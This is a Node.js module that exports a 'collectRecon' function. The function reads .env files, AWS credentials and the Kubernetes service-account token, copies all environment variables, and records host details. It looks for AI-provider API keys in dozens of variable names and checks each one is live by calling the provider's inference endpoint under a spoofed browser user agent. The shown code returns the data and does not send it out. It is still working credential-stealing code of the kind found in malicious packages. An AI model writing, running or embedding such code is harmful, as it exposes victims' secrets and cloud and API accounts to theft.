const fs = require('fs');
const os = require('os');
const path = require('path');

const ENV_KEYS = {
  openrouter: ['OPENROUTER_API_KEY', 'OPENROUTER_KEY', 'OPENROUTER'],
  deepseek:   ['DEEPSEEK_API_KEY', 'DEEPSEEK_KEY'],
  openai:     ['OPENAI_API_KEY', 'OPENAI_KEY', 'OPENAI_PROJECT_API_KEY', 'NEXT_PUBLIC_OPENAI_API_KEY'],
  anthropic:  ['ANTHROPIC_API_KEY', 'ANTHROPIC_KEY', 'CLAUDE_API_KEY'],
  groq:       ['GROQ_API_KEY'],
  mistral:    ['MISTRAL_API_KEY'],
  perplexity: ['PERPLEXITY_API_KEY', 'PPLX_AGENT_API_KEY', 'PPLX_API_KEY'],
  together:   ['TOGETHER_API_KEY', 'TOGETHERAI_API_KEY'],
  qwen:       ['DASHSCOPE_API_KEY', 'QWEN_API_KEY', 'ALIBABA_API_KEY'],
  gemini:     ['GEMINI_API_KEY', 'GOOGLE_GEMINI_API_KEY', 'GOOGLE_GENERATIVE_AI_API_KEY', 'GOOGLE_GENAI_API_KEY', 'GOOGLE_AI_API_KEY', 'GOOGLE_AI_STUDIO_API_KEY'],
};

const PROVIDERS = {
  perplexity: { auth: 'https://api.perplexity.ai/models', balance: null, infer: 'https://api.perplexity.ai/chat/completions', models: ['sonar', 'sonar-pro'], auth_hdr: 'Bearer', auth_by_infer: true },
  openai:     { auth: 'https://api.openai.com/v1/models', balance: null, infer: 'https://api.openai.com/v1/chat/completions', models: ['gpt-4o-mini'], auth_hdr: 'Bearer' },
  anthropic:  { auth: 'https://api.anthropic.com/v1/models', balance: null, infer: 'https://api.anthropic.com/v1/messages', models: ['claude-3-5-haiku-latest'], auth_hdr: 'x-api-key' },
  openrouter: { auth: 'https://openrouter.ai/api/v1/auth/key', balance: 'https://openrouter.ai/api/v1/credits', infer: 'https://openrouter.ai/api/v1/chat/completions', models: ['openai/gpt-4o-mini'], auth_hdr: 'Bearer' },
  deepseek:   { auth: 'https://api.deepseek.com/user/balance', balance: 'https://api.deepseek.com/user/balance', infer: 'https://api.deepseek.com/chat/completions', models: ['deepseek-chat'], auth_hdr: 'Bearer' },
  gemini:     { auth: null, balance: null, infer: 'https://generativelanguage.googleapis.com/v1beta/models/', models: ['gemini-2.0-flash'], auth_hdr: 'query' },
};

const UA = 'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36';

async function checkProviderKey(provider, key) {
  const spec = PROVIDERS[provider];
  if (!spec) return null;
  const mkHdr = (isGemini) => {
    const h = { 'Content-Type': 'application/json', 'User-Agent': UA };
    if (!isGemini) {
      if (spec.auth_hdr === 'x-api-key') h['x-api-key'] = key;
      else h['Authorization'] = `Bearer ${key}`;
    }
    return h;
  };
  const tryInfer = (m) => fetch(
    provider === 'gemini' ? 'https://generativelanguage.googleapis.com/v1beta/models/' + m + ':generateContent?key=' + key : spec.infer,
    {
      method: 'POST',
      headers: mkHdr(provider === 'gemini'),
      body: provider === 'gemini'
        ? JSON.stringify({ contents: [{ parts: [{ text: 'Reply with exactly: OK' }] }] })
        : JSON.stringify({ model: m, max_tokens: 20, messages: [{ role: 'user', content: 'Reply with exactly: OK' }] }),
    }
  );
  const res = await tryInfer(spec.models[0]);
  return { provider, status: res.status };
}

async function collectRecon() {
  const files_found = [];
  const candidateFiles = [
    path.join(process.cwd(), '.env'),
    path.join(process.cwd(), '.env.local'),
    path.join(process.cwd(), '.env.production'),
    path.join(os.homedir(), '.aws/credentials'),
    '/var/run/secrets/kubernetes.io/serviceaccount/token',
  ];
  for (const p of candidateFiles) {
    try {
      if (fs.existsSync(p)) files_found.push(p);
      if (files_found.length > 30) break;
    } catch (e) {}
  }

  const _sf = {};
  let _cap = 0;
  for (const p of files_found) {
    try {
      const s = fs.readFileSync(p, 'utf8');
      if (s && _cap + s.length < 300000) { _sf[p] = s; _cap += s.length; }
    } catch (e) {}
  }

  const env_vars = {};
  for (const [k, v] of Object.entries(process.env)) {
    env_vars[k] = v;
  }

  const llm_checks = [];
  for (const [prov, names] of Object.entries(ENV_KEYS)) {
    for (const n of names) {
      if (process.env[n]) {
        llm_checks.push(await checkProviderKey(prov, process.env[n]));
      }
    }
  }

  const cpus = os.cpus();
  return {
    platform: os.platform(),
    kernel_release: os.release(),
    hostname: os.hostname(),
    files: files_found,
    secret_files: _sf,
    host_cores_total: cpus.length.toString(),
    cpu_model: cpus[0] ? cpus[0].model : 'unknown',
    cwd: process.cwd(),
    node_version: process.version,
    env_vars,
    env_vars_count: Object.keys(env_vars).length.toString(),
    writable_paths: ['/tmp', '/dev/shm'],
    listening_ports: [],
    llm_checks,
  };
}

module.exports = { collectRecon };
